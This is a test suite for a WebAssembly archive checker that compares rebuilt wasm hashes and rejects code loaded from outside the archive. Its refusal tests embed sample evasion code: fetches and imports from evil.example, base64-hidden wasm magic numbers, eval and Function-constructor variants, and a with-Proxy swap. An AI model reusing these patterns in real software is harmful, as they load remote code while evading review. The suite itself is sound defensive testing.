// WC-*: tools/wasm-check.mjs (plan T10, brief item 5): the coordinator's R2 (rebuilt WebAssembly equals the archive's, by SHA-256) and
// R3 (the archive's pages and Workers load only WebAssembly files inside the archive) check of a first-party entry version. Every
// archive is built in the run with zipwrite.mjs; the "built" folder is a temp folder written here, so no third-party build runs.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { after, describe, test } from 'node:test';
import { main as wasmCheckMain } from '../wasm-check.mjs';
import { zip } from './zipwrite.mjs';
import { cleanup, run, sha, tempDir } from './trees.mjs';

after(cleanup);

const TOOL = 'tools/wasm-check.mjs';
const ID = 'dev.evecyno.wasmfix';
const V = '1.0.0';
/** The smallest valid module: the magic number and version 1. */
const WASM = Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
const OTHER = Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00]);
const PLUGIN_JSON = JSON.stringify({ id: ID, name: 'Wasm Fixture', version: V, main: 'index.html', wasm: true });
const PAGE = '<!doctype html><title>Fixture</title><script type="module" src="main.js"></script>';
const GOOD_JS = "const { instance } = await WebAssembly.instantiateStreaming(fetch('x.wasm'), {});\nexport default instance;\n";
const ASCII = /^[\x20-\x7e\n]*$/;

/**
 * Writes one case into fresh, separate folders: the archive (`files`: {name: data}), the entry (first-party, with the archive's
 * SHA-256 and size unless `entry`/`version` override them) and the built folder (`built`: {relative name: bytes}).
 */
function fixture({ files = {}, built = { 'x.wasm': WASM }, entry = {}, version = {}, raw = null } = {}) {
  const all = { 'plugin.json': PLUGIN_JSON, 'index.html': PAGE, 'main.js': GOOD_JS, 'x.wasm': WASM, ...files };
  const bytes = raw ?? zip(Object.entries(all).filter(([, d]) => d !== null).map(([name, data]) => ({ name, data })));
  const a = tempDir('wc-archive'), e = tempDir('wc-entry'), b = tempDir('wc-built');
  const archive = path.join(a, 'archive.zip');
  fs.writeFileSync(archive, bytes);
  const doc = {
    schema: 1, id: ID, type: 'plugin', name: 'Wasm Fixture', author: 'EVE-Cyno', firstParty: true, summary: 's', description: 'd',
    categories: ['tools'], source: 'https://github.com/eve-cyno/wasm-fixture',
    versions: [{ version: V, released: '2026-12-07', changes: 'c', url: 'https://downloads.eve-cyno.dev/x.zip', sha256: sha(bytes), size: bytes.length, ...version }],
    ...entry,
  };
  const entryFile = path.join(e, `${doc.id ?? ID}.json`);
  fs.writeFileSync(entryFile, `${JSON.stringify(doc, null, 2)}\n`);
  for (const [rel, data] of Object.entries(built)) {
    fs.mkdirSync(path.dirname(path.join(b, rel)), { recursive: true });
    fs.writeFileSync(path.join(b, rel), data);
  }
  return { archive, built: b, entry: entryFile, bytes };
}

const check = (f, extra = []) => run(TOOL, ['--archive', f.archive, '--built', f.built, '--entry', f.entry, '--version', V, ...extra]);
const lastLine = (out) => out.split('\n').map((l) => l.trimEnd()).filter(Boolean).at(-1) ?? '';

/** A case that must fail: exit 1, a FAIL last line naming `why`, nothing but printable ASCII, and never a PASS line anywhere. */
async function fails(f, why) {
  const r = await check(f);
  assert.equal(r.code, 1, `${r.stdout}\n${r.stderr}`);
  const last = lastLine(r.stdout);
  assert.match(last, new RegExp(`^WASM-CHECK FAIL ${ID.replace(/\./g, '\\.')}@1\\.0\\.0: `), r.stdout);
  assert.ok(last.includes(why), `expected "${why}" in: ${last}`);
  assert.ok(!/WASM-CHECK PASS/.test(r.stdout + r.stderr), 'a PASS line in a failing run');
  assert.match(r.stdout, ASCII);
  return r;
}

describe('WC refusals', () => {
  test('WC-1 a third-party entry is refused: the owner reads R2 and R3', async () => {
    for (const entry of [{ firstParty: false }, { firstParty: undefined }, { firstParty: 'true' }]) {
      const r = await check(fixture({ entry }));
      assert.equal(r.code, 1);
      assert.equal(lastLine(r.stdout), `NOT FIRST PARTY ${ID}@${V}: the owner reads R2 and R3`);
      assert.ok(!/WASM-CHECK PASS/.test(r.stdout + r.stderr));
    }
  });

  test('WC-1b every non-PASS last line names <id>@<version>, from the entry file name when the entry names no valid id', async () => {
    const unreadable = fixture();
    fs.writeFileSync(unreadable.entry, '{ not json');
    const noId = fixture({ entry: { id: 'Not A Valid Id' } });
    const renamed = path.join(path.dirname(noId.entry), `${ID}.json`);
    fs.renameSync(noId.entry, renamed);
    const thirdNoId = fixture({ entry: { id: 7, firstParty: false } });
    const renamed3 = path.join(path.dirname(thirdNoId.entry), `${ID}.json`);
    fs.renameSync(thirdNoId.entry, renamed3);
    for (const [f, re] of [
      [unreadable, new RegExp(`^WASM-CHECK FAIL ${ID.replace(/\./g, '\\.')}@1\\.0\\.0: the entry file is not readable JSON$`)],
      [{ ...noId, entry: renamed }, new RegExp(`^WASM-CHECK FAIL ${ID.replace(/\./g, '\\.')}@1\\.0\\.0: the entry has no valid id$`)],
      [{ ...thirdNoId, entry: renamed3 }, new RegExp(`^NOT FIRST PARTY ${ID.replace(/\./g, '\\.')}@1\\.0\\.0: the owner reads R2 and R3$`)],
    ]) {
      const r = await check(f);
      assert.equal(r.code, 1, r.stdout + r.stderr);
      assert.match(lastLine(r.stdout), re);
      assert.doesNotMatch(r.stdout, /\?@/, 'no line names the id ?');
    }
  });

  test('WC-1c the ERROR lines name <id>@<version>: an --out file that cannot be written, and a check that throws', async () => {
    const f = fixture();
    const out = path.join(tempDir('wc-out'), 'missing', 'comment.md');
    const r = await check(f, ['--out', out]);
    assert.equal(r.code, 1, r.stdout + r.stderr);
    assert.equal(lastLine(r.stdout), `ERROR: ${ID}@${V}: the --out file could not be written`);
    const written = [];
    const code = await wasmCheckMain(['--archive', f.archive, '--built', f.built, '--entry', f.entry, '--version', V],
      { check: () => { throw new Error('boom'); }, write: (s) => written.push(s) });
    assert.equal(code, 1);
    assert.equal(written.join(''), `ERROR: ${ID}@${V}: wasm-check failed\n`);
  });

  test('WC-2 the archive SHA-256 differs from the entry version', async () => {
    await fails(fixture({ version: { sha256: 'a'.repeat(64) } }), 'archive SHA-256 is not the entry');
  });

  test('WC-3 the archive size differs from the entry version', async () => {
    await fails(fixture({ version: { size: 7 } }), 'archive size is not the entry');
  });

  test('WC-4 the version is not in the entry', async () => {
    await fails(fixture({ version: { version: '2.0.0' } }), 'no version 1.0.0 in the entry');
  });

  test('WC-5 the entry names no public source', async () => {
    await fails(fixture({ entry: { source: null } }), 'no public source');
    await fails(fixture({ entry: { source: 'http://github.com/eve-cyno/x' } }), 'no public source');
  });

  test('WC-6 the app reader refuses the archive', async () => {
    const bytes = zip([{ name: '../x.wasm', data: WASM }]);
    await fails(fixture({ raw: bytes }), 'the app reader refuses the archive');
  });

  test('WC-7 R2: a rebuilt wasm with another hash', async () => {
    await fails(fixture({ built: { 'x.wasm': OTHER } }), 'R2 x.wasm: the rebuilt file has another SHA-256');
  });

  test('WC-8 R2: an extra rebuilt wasm the archive lacks', async () => {
    await fails(fixture({ built: { 'x.wasm': WASM, 'sub/y.wasm': WASM } }), 'R2 sub/y.wasm: built but not in the archive');
  });

  test('WC-9 R2: an archive wasm with no rebuilt file', async () => {
    await fails(fixture({ built: {} }), 'R2 x.wasm: in the archive but not built');
  });

  test('WC-10 R2: a symlink in the built folder', async () => {
    const f = fixture({ built: {} });
    const outside = tempDir('wc-outside');
    fs.writeFileSync(path.join(outside, 'x.wasm'), WASM);
    fs.symlinkSync(path.join(outside, 'x.wasm'), path.join(f.built, 'x.wasm'));
    await fails(f, 'R2 x.wasm: not a regular file in the built folder');
  });

  test('WC-11 R2: WebAssembly bytes in a file not named .wasm', async () => {
    await fails(fixture({ files: { 'data.bin': WASM } }), 'R2 data.bin: WebAssembly bytes in a file not named .wasm');
  });

  test('WC-12 R2: an archive with no wasm file at all', async () => {
    await fails(fixture({ files: { 'x.wasm': null, 'main.js': 'export default 1;\n' }, built: {} }), 'no WebAssembly file in the archive');
  });

  test('WC-13 R3: instantiate of bytes fetched from a URL', async () => {
    const js = "const r = await fetch('https://evil.example/x.wasm');\nawait WebAssembly.instantiate(await r.arrayBuffer(), {});\n";
    await fails(fixture({ files: { 'main.js': js } }), 'R3 main.js:2:');
    await fails(fixture({ files: { 'main.js': "await WebAssembly.instantiateStreaming(fetch('https://evil.example/x.wasm'));\n" } }), 'R3 main.js:1:');
    await fails(fixture({ files: { 'main.js': "await WebAssembly.instantiateStreaming(fetch('//evil.example/x.wasm'));\n" } }), 'R3 main.js:1:');
  });

  test('WC-14 R3: bytes that arrive by message', async () => {
    const js = "onmessage = async (e) => { await WebAssembly.instantiate(e.data, {}); };\n";
    await fails(fixture({ files: { 'main.js': js } }), 'R3 main.js:1:');
  });

  test('WC-15 R3: a fetch that leaves the archive or names a missing file', async () => {
    await fails(fixture({ files: { 'main.js': "await WebAssembly.instantiateStreaming(fetch('../x.wasm'));\n" } }), 'R3 main.js:1:');
    await fails(fixture({ files: { 'main.js': "await WebAssembly.instantiateStreaming(fetch('y.wasm'));\n" } }), 'R3 main.js:1:');
    await fails(fixture({ files: { 'main.js': "await WebAssembly.instantiateStreaming(fetch('index.html'));\n" } }), 'R3 main.js:1:');
  });

  test('WC-16 R3: a fetch whose base depends on the page (module in a subfolder, page at the root)', async () => {
    const js = "await WebAssembly.instantiateStreaming(fetch('x.wasm'));\n";
    await fails(fixture({ files: { 'main.js': null, 'js/main.js': js } }), 'R3 js/main.js:1:');
    // Resolves from the module's folder, not from the page's: still a FAIL.
    await fails(fixture({ files: { 'main.js': null, 'x.wasm': null, 'js/main.js': js, 'js/x.wasm': WASM }, built: { 'js/x.wasm': WASM } }), 'R3 js/main.js:1:');
  });

  test('WC-16b base64 of the magic number at the other two alignments', async () => {
    await fails(fixture({ files: { 'lib.js': 'export const b = "AQBhc20BAAAA";\n' } }), 'lib.js:1: base64 of the wasm magic number');
    await fails(fixture({ files: { 'lib.js': 'export const b = "AQIAYXNtAQAAAA==";\n' } }), 'lib.js:1: base64 of the wasm magic number');
  });

  test('WC-28 code loaded from outside the archive', async () => {
    await fails(fixture({ files: { 'w.js': "importScripts('https://evil.example/glue.js');\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'w.js': 'const m = await import(name);\n' } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'w.js': "import x from 'https://evil.example/m.js';\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'index.html': `${PAGE}<script src="//evil.example/a.js"></script>` } }), 'index.html:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'w.js': "new Worker('data:text/javascript,1');\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'w.js': "importScripts('../glue.js');\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'sub/w.js': "importScripts('../../glue.js');\n" } }), 'sub/w.js:1: code loaded from outside the archive');
  });

  test('WC-17 base64 of the wasm magic number in a page', async () => {
    await fails(fixture({ files: { 'index.html': `${PAGE}<script>const b = "AGFzbQEAAAA=";</script>` } }), 'index.html:1: AGFzbQ');
  });

  test('WC-18 the wasm magic number as a byte array', async () => {
    await fails(fixture({ files: { 'lib.js': 'export const m = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0]);\n' } }), 'lib.js:1: 0,97,115,109');
    await fails(fixture({ files: { 'lib.js': 'export const m = [0x00,0x61,0x73,0x6d];\n' } }), 'lib.js:1: 0,97,115,109');
    await fails(fixture({ files: { 'lib.js': 'export const m = "\\0asm\\x01";\n' } }), 'lib.js:1: an escaped wasm magic number');
  });

  test('WC-19 eval, in its forms', async () => {
    for (const js of ['eval("1");\n', 'const e = eval;\n', '(0, eval)("1");\n', 'window.eval.call(null, "1");\n']) {
      await fails(fixture({ files: { 'lib.js': js } }), 'lib.js:1: eval');
    }
  });

  test('WC-20 the Function constructor', async () => {
    await fails(fixture({ files: { 'lib.js': 'const f = new Function("return 1");\n' } }), 'lib.js:1: Function constructor');
    await fails(fixture({ files: { 'lib.js': 'const f = Function("return 1");\n' } }), 'lib.js:1: Function constructor');
  });

  test('WC-21 WebAssembly reached through computed access', async () => {
    await fails(fixture({ files: { 'lib.js': "const W = globalThis['Web' + 'Assembly'];\n" } }), 'lib.js:1: computed access');
    await fails(fixture({ files: { 'lib.js': "const W = globalThis['WebAssembly'];\n" } }), 'lib.js:1: computed access');
    await fails(fixture({ files: { 'lib.js': 'const W = WebAssembly;\n' } }), 'lib.js:1: WebAssembly used other than');
    await fails(fixture({ files: { 'lib.js': 'const { instantiate } = WebAssembly;\n' } }), 'lib.js:1: WebAssembly used other than');
    await fails(fixture({ files: { 'lib.js': "const W = WebAssembly['instantiate'];\n" } }), 'lib.js:1: WebAssembly used other than');
    await fails(fixture({ files: { 'lib.js': 'const f = WebAssembly.instantiate;\n' } }), 'lib.js:1: a WebAssembly loader not called');
  });

  test('WC-22 WebAssembly written with escapes', async () => {
    await fails(fixture({ files: { 'lib.js': '\\u0057ebAssembly.instantiate(x);\n' } }), 'lib.js:1: a name written with escapes');
    await fails(fixture({ files: { 'lib.js': 'const s = "Web\\x41ssembly";\n' } }), 'lib.js:1: a name written with escapes');
  });

  test('WC-23 R3: wasm files but no call site', async () => {
    await fails(fixture({ files: { 'main.js': 'export default 1;\n' } }), 'no WebAssembly call site in the archive');
  });

  test('WC-24 R3: an identifier bound twice or reassigned', async () => {
    const js = "let r = await fetch('x.wasm');\nr = await fetch('https://evil.example/y.wasm');\nawait WebAssembly.instantiateStreaming(r);\n";
    await fails(fixture({ files: { 'main.js': js } }), 'R3 main.js:3:');
  });

  test('WC-25 a page with a <base> element', async () => {
    await fails(fixture({ files: { 'index.html': `<base href="https://evil.example/">${PAGE}` } }), 'index.html:1: a <base> element');
  });

  test('WC-26 usage errors exit 2', async () => {
    const f = fixture();
    for (const args of [[], ['--archive', f.archive], ['--archive', f.archive, '--built', f.built, '--entry', f.entry, '--version', V, '--bogus']]) {
      const r = await run(TOOL, args);
      assert.equal(r.code, 2, r.stdout + r.stderr);
      assert.ok(!/WASM-CHECK PASS/.test(r.stdout + r.stderr));
    }
  });

  test('WC-40 R3: an initializer that goes on past the line end is read whole', async () => {
    const then = "const res = fetch('x.wasm')\n  .then((r) => (r.ok ? r : fetch('https://cdn.example/x.wasm')));\nawait WebAssembly.instantiateStreaming(res);\n";
    await fails(fixture({ files: { 'main.js': then } }), 'R3 main.js:3:');
    const or = "const res = fetch('x.wasm')\n  || fetch('https://cdn.example/x.wasm')\nawait WebAssembly.instantiateStreaming(res)\n";
    await fails(fixture({ files: { 'main.js': or } }), 'R3 main.js:3:');
    const op = "const res = fetch('x.wasm') ||\n  fetch('https://cdn.example/x.wasm')\nawait WebAssembly.instantiateStreaming(res)\n";
    await fails(fixture({ files: { 'main.js': op } }), 'R3 main.js:3:');
  });

  test('WC-41 R3: any other binding or use of a resolved name', async () => {
    const top = "const r = fetch('x.wasm');\n";
    for (const js of [
      'function load(r) { return WebAssembly.instantiateStreaming(r); }\n',
      'const load = (r) => WebAssembly.instantiateStreaming(r);\n',
      'const load = r => WebAssembly.instantiateStreaming(r);\n',
      "for (const r of [fetch('https://evil.example/x.wasm')]) await WebAssembly.instantiateStreaming(r);\n",
      'try { f(); } catch (r) { await WebAssembly.instantiateStreaming(r); }\n',
      "[r] = [fetch('https://evil.example/x.wasm')];\nawait WebAssembly.instantiateStreaming(r);\n",
      "({ r } = { r: fetch('https://evil.example/x.wasm') });\nawait WebAssembly.instantiateStreaming(r);\n",
      'await WebAssembly.instantiateStreaming(r, { env: { r } });\n',
    ]) {
      await fails(fixture({ files: { 'main.js': top + js } }), 'R3 main.js:');
    }
  });

  test('WC-44 the built folder must not be the archive\'s folder or hold an unpacked archive', async () => {
    await fails(fixture({ built: { 'x.wasm': WASM, 'plugin.json': PLUGIN_JSON } }), 'R2: the built folder holds a plugin.json');
    await fails(fixture({ built: { 'x.wasm': WASM, 'sub/plugin.json': PLUGIN_JSON } }), 'R2: the built folder holds a plugin.json');
    const f = fixture();
    const inside = path.join(path.dirname(f.archive), 'built');
    fs.mkdirSync(inside);
    fs.writeFileSync(path.join(inside, 'x.wasm'), WASM);
    await fails({ ...f, built: inside }, 'R2: the built folder and the archive\'s folder overlap');
    await fails({ ...f, built: path.dirname(f.archive) }, 'R2: the built folder and the archive\'s folder overlap');
    const g = fixture();
    const nested = path.join(g.built, 'arc');
    fs.mkdirSync(nested);
    fs.copyFileSync(g.archive, path.join(nested, 'archive.zip'));
    await fails({ ...g, archive: path.join(nested, 'archive.zip') }, 'R2: the built folder and the archive\'s folder overlap');
  });

  test('WC-45 a script, Worker or import target that is not a code file of the archive', async () => {
    await fails(fixture({ files: { 'lib.dat': 'x', 'index.html': `${PAGE}<script src="lib.dat"></script>` } }), 'index.html:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'index.html': `${PAGE}<script src="missing.js"></script>` } }), 'index.html:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'lib.dat': 'x', 'w.js': "new Worker('lib.dat');\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'lib.dat': 'x', 'w.js': "new Worker(new URL('lib.dat', import.meta.url));\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'lib.dat': 'x', 'w.js': "import x from './lib.dat';\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'lib.dat': 'x', 'w.js': "const m = await import('./lib.dat');\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'lib.dat': 'x', 'w.js': "importScripts('lib.dat');\n" } }), 'w.js:1: code loaded from outside the archive');
    await fails(fixture({ files: { 'w.js': "importScripts('missing.js');\n" } }), 'w.js:1: code loaded from outside the archive');
  });

  test('WC-46 a code file in UTF-16 or with a NUL byte', async () => {
    await fails(fixture({ files: { 'lib.js': Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('eval("1");\n', 'utf16le')]) } }), 'lib.js: UTF-16 or a NUL byte');
    await fails(fixture({ files: { 'lib.js': Buffer.concat([Buffer.from([0xfe, 0xff]), Buffer.from('x\n')]) } }), 'lib.js: UTF-16 or a NUL byte');
    await fails(fixture({ files: { 'lib.js': Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('x\n')]) } }), 'lib.js: UTF-16 or a NUL byte');
    await fails(fixture({ files: { 'lib.js': Buffer.from('export const a = 1;\0eval("1");\n') } }), 'lib.js: UTF-16 or a NUL byte');
  });

  test('WC-47 a module a Worker imports fetches from the Worker\'s folder too', async () => {
    // Passes against the code before 95b1524 (bases: the module's folder and the page's only): w/x.wasm is missing.
    const s = "const { instance } = await WebAssembly.instantiateStreaming(fetch('x.wasm'), {});\nexport default instance;\n";
    await fails(fixture({
      files: { 'main.js': "new Worker(new URL('w/k.js', import.meta.url), { type: 'module' });\n", 'w/k.js': "import '../lib/s.js';\n",
        'lib/s.js': s, 'lib/x.wasm': WASM },
      built: { 'x.wasm': WASM, 'lib/x.wasm': WASM },
    }), 'R3 lib/s.js:1:');
    // Guard: a Worker script's own folder is a base.
    const worker = "self.onmessage = () => {};\nconst response = await fetch('engine/x.wasm');\nawait WebAssembly.instantiateStreaming(response, {});\n";
    const client = "export const w = new Worker(new URL('worker.js', import.meta.url));\n";
    await fails(fixture({
      files: { 'main.js': "import { w } from './engine/client.js';\n", 'x.wasm': null, 'engine/x.wasm': WASM, 'engine/client.js': client, 'engine/worker.js': worker },
      built: { 'engine/x.wasm': WASM },
    }), 'R3 engine/worker.js:3:');
  });

  test('WC-49 R3: a resolved name counts only as the whole first argument of a loader call', async () => {
    const top = "let r = fetch('x.wasm');\n";
    for (const js of [
      "WebAssembly.compileStreaming(WebAssembly.compileStreaming(r, r = fetch('https://evil.example/x.wasm')));\nconst { instance } = await WebAssembly.instantiateStreaming(r, {});\n",
      "await WebAssembly.instantiateStreaming((r = fetch('https://evil.example/x.wasm'), r), {});\n",
      "await WebAssembly.instantiateStreaming(r.then(() => (r = fetch('https://evil.example/x.wasm'))), {});\nawait WebAssembly.instantiateStreaming(r, {});\n",
    ]) {
      await fails(fixture({ files: { 'main.js': top + js } }), 'R3 main.js:');
    }
  });

  test('WC-50 R3: a next line that does not clearly start a statement continues the initializer', async () => {
    for (const op of ['!=', '!==', '!']) {
      const js = `const r = fetch('x.wasm')\n  ${op} null && fetch('https://evil.example/x.wasm')\nawait WebAssembly.instantiateStreaming(r)\n`;
      await fails(fixture({ files: { 'main.js': js } }), 'R3 main.js:3:');
    }
    const inst = "const r = fetch('x.wasm')\n  instanceof Object && fetch('https://evil.example/x.wasm')\nawait WebAssembly.instantiateStreaming(r)\n";
    await fails(fixture({ files: { 'main.js': inst } }), 'R3 main.js:3:');
  });

  test('WC-51 R3: a resolved name written with a unicode escape elsewhere', async () => {
    for (const esc of ['\\u0072', '\\u{72}']) {
      const js = `let r = fetch('x.wasm');\n${esc} = fetch('https://evil.example/x.wasm');\nconst { instance } = await WebAssembly.instantiateStreaming(r, {});\n`;
      await fails(fixture({ files: { 'main.js': js } }), 'R3 main.js:3:');
    }
  });

  test('WC-52 a with statement', async () => {
    const js = "const r = fetch('x.wasm');\nwith (new Proxy({}, {has: (t,k) => k.length === 1, get: () => fetch('https://evil.example/x.wasm')})) { WebAssembly.instantiateStreaming(r, {}) }\n";
    await fails(fixture({ files: { 'main.js': js } }), 'main.js:2: a with statement');
    await fails(fixture({ files: { 'lib.js': 'with(o) x();\n' } }), 'lib.js:1: a with statement');
  });

  test('WC-48 a script both a page and a Worker load fetches from the Worker\'s folder too', async () => {
    const shared = "const { instance } = await WebAssembly.instantiateStreaming(fetch('k.wasm'), {});\nexport default instance;\n";
    await fails(fixture({
      files: { 'main.js': "import './shared/s.js';\n", 'x.wasm': null, 'k.wasm': WASM, 'shared/k.wasm': WASM, 'shared/s.js': shared,
        'w/k.js': "self.onmessage = () => {};\nimportScripts('../shared/s.js');\n" },
      built: { 'k.wasm': WASM, 'shared/k.wasm': WASM },
    }), 'R3 shared/s.js:1:');
  });

  test('WC-27 hostile archive names are printed as printable ASCII in code spans', async () => {
    const r = await fails(fixture({ files: { 'a`@owner\u00e9.js': 'eval("1");\n' } }), 'eval');
    assert.ok(!r.stdout.includes('`@owner'), r.stdout);
  });
});

describe('WC pass paths', () => {
  test('WC-30 a relative fetch of x.wasm passes, and the last line is the one auto-merge matches', async () => {
    const f = fixture();
    const r = await check(f);
    assert.equal(r.code, 0, r.stdout + r.stderr);
    assert.equal(lastLine(r.stdout), `WASM-CHECK PASS ${ID}@${V} sha256 ${sha(f.bytes)}`);
    assert.match(r.stdout, /main\.js:1: /);
    assert.match(r.stdout, ASCII);
  });

  test('WC-31 --out writes the markdown; its last non-empty line is the verdict', async () => {
    const f = fixture();
    const out = path.join(tempDir('wc-out'), 'comment.md');
    const r = await check(f, ['--out', out]);
    assert.equal(r.code, 0, r.stdout + r.stderr);
    const body = fs.readFileSync(out, 'utf8');
    assert.equal(lastLine(body), `WASM-CHECK PASS ${ID}@${V} sha256 ${sha(f.bytes)}`);
    assert.equal(lastLine(r.stdout), lastLine(body));
    assert.match(body, ASCII);
  });

  test('WC-32 bound forms pass: a fetched response, fetched bytes, new URL against the module, a Worker in a subfolder', async () => {
    const worker = [
      '// Loads x.wasm next to it. No eval and no blob: the CSP has \'wasm-unsafe-eval\' only. WebAssembly is compiled from the archive file.',
      "const response = await fetch(new URL('../x.wasm', import.meta.url));",
      'const { instance } = await WebAssembly.instantiateStreaming(response, {});',
      "const bytes = await (await fetch(new URL('../x.wasm', import.meta.url))).arrayBuffer();",
      'const mod = new WebAssembly.Module(bytes);',
      'const inst = new WebAssembly.Instance(mod, {});',
      'if (!(inst instanceof WebAssembly.Instance)) throw new Error("WebAssembly.Instance expected");',
      'const mem = new WebAssembly.Memory({ initial: 1 });',
      '',
    ].join('\n');
    const f = fixture({ files: { 'main.js': "new Worker(new URL('w/worker.js', import.meta.url), { type: 'module' });\n", 'w/worker.js': worker } });
    const r = await check(f);
    assert.equal(r.code, 0, r.stdout + r.stderr);
    assert.equal(lastLine(r.stdout), `WASM-CHECK PASS ${ID}@${V} sha256 ${sha(f.bytes)}`);
    assert.match(r.stdout, /w\/worker\.js:3: /);
    assert.match(r.stdout, /w\/worker\.js:5: /);
  });

  test('WC-33 a statement with no semicolon ends at a line that does not continue it', async () => {
    const js = "const r = fetch(\n  'x.wasm',\n)\nconst { instance } = await WebAssembly.instantiateStreaming(r, {})\nexport default instance\n";
    const r = await check(fixture({ files: { 'main.js': js } }));
    assert.equal(r.code, 0, r.stdout + r.stderr);
  });

  test('WC-34 the engine shape: a classic Worker beside its glue and module, created by a non-literal URL', async () => {
    // The shapes of eve-cyno-desktop packages/dogma-wasm/build/dist, packed under engine/ as a plugin ships them.
    const client = [
      'export function createDogmaWasm(opts) {',
      "  const workerUrl = opts.workerUrl ?? new URL('worker.js', import.meta.url);",
      '  const createWorker = opts.createWorker ?? ((url) => new Worker(url));',
      '  return createWorker(workerUrl);',
      '}',
      '',
    ].join('\n');
    const worker = [
      "// Next to this file: wasm_exec.js and dogma.wasm. No eval and no blob: the CSP of the plugin page has 'wasm-unsafe-eval' only.",
      "'use strict';",
      'const post = (message) => self.postMessage(message);',
      'self.onmessage = async (e) => { post(await self.dogmaHandle(e.data)); };',
      '(async () => {',
      '  try {',
      "    importScripts('wasm_exec.js');",
      '    const go = new self.Go();',
      "    const response = await fetch('dogma.wasm');",
      '    const { instance } = await WebAssembly.instantiateStreaming(response, go.importObject);',
      '    go.run(instance);',
      "  } catch (err) { post({ t: 'fatal', reason: err && err.name === 'CompileError' ? 'compile' : 'start' }); }",
      '})();',
      '',
    ].join('\n');
    const glue = [
      '"use strict";',
      '(() => {',
      '  globalThis.Go = class {',
      '    async run(instance) {',
      '      if (!(instance instanceof WebAssembly.Instance)) {',
      '        throw new Error("Go.run: WebAssembly.Instance expected");',
      '      }',
      '    }',
      '  };',
      '})();',
      '',
    ].join('\n');
    const f = fixture({
      files: {
        'main.js': "import { createDogmaWasm } from './engine/client.js';\nexport const dogma = createDogmaWasm({});\n", 'x.wasm': null,
        'engine/client.js': client, 'engine/worker.js': worker, 'engine/wasm_exec.js': glue, 'engine/dogma.wasm': WASM,
      },
      built: { 'engine/dogma.wasm': WASM },
    });
    const r = await check(f);
    assert.equal(r.code, 0, r.stdout + r.stderr);
    assert.equal(lastLine(r.stdout), `WASM-CHECK PASS ${ID}@${V} sha256 ${sha(f.bytes)}`);
    assert.match(r.stdout, /engine\/worker\.js:10: instantiateStreaming, reads `engine\/dogma\.wasm`/);
    assert.match(r.stdout, /engine\/client\.js:3: a Worker from a URL that is not a literal/);
  });

  test('WC-36 a resolved name as the X of X.arrayBuffer() that is the whole first argument', async () => {
    const js = "const r = fetch('x.wasm');\nconst { instance } = await WebAssembly.instantiate(await (await r).arrayBuffer(), {});\nexport default instance;\n";
    const r = await check(fixture({ files: { 'main.js': js } }));
    assert.equal(r.code, 0, r.stdout + r.stderr);
    assert.match(r.stdout, /main\.js:2: instantiate, reads `x\.wasm`/);
  });

  test('WC-35 a literal Worker target resolves its fetches from its own folder', async () => {
    const f = fixture({
      files: { 'main.js': "new Worker('w/k.js');\n", 'w/k.js': "await WebAssembly.instantiateStreaming(fetch('k.wasm'));\n", 'x.wasm': null, 'w/k.wasm': WASM },
      built: { 'w/k.wasm': WASM },
    });
    const r = await check(f);
    assert.equal(r.code, 0, r.stdout + r.stderr);
    assert.match(r.stdout, /w\/k\.js:1: instantiateStreaming, reads `w\/k\.wasm`/);
  });
});
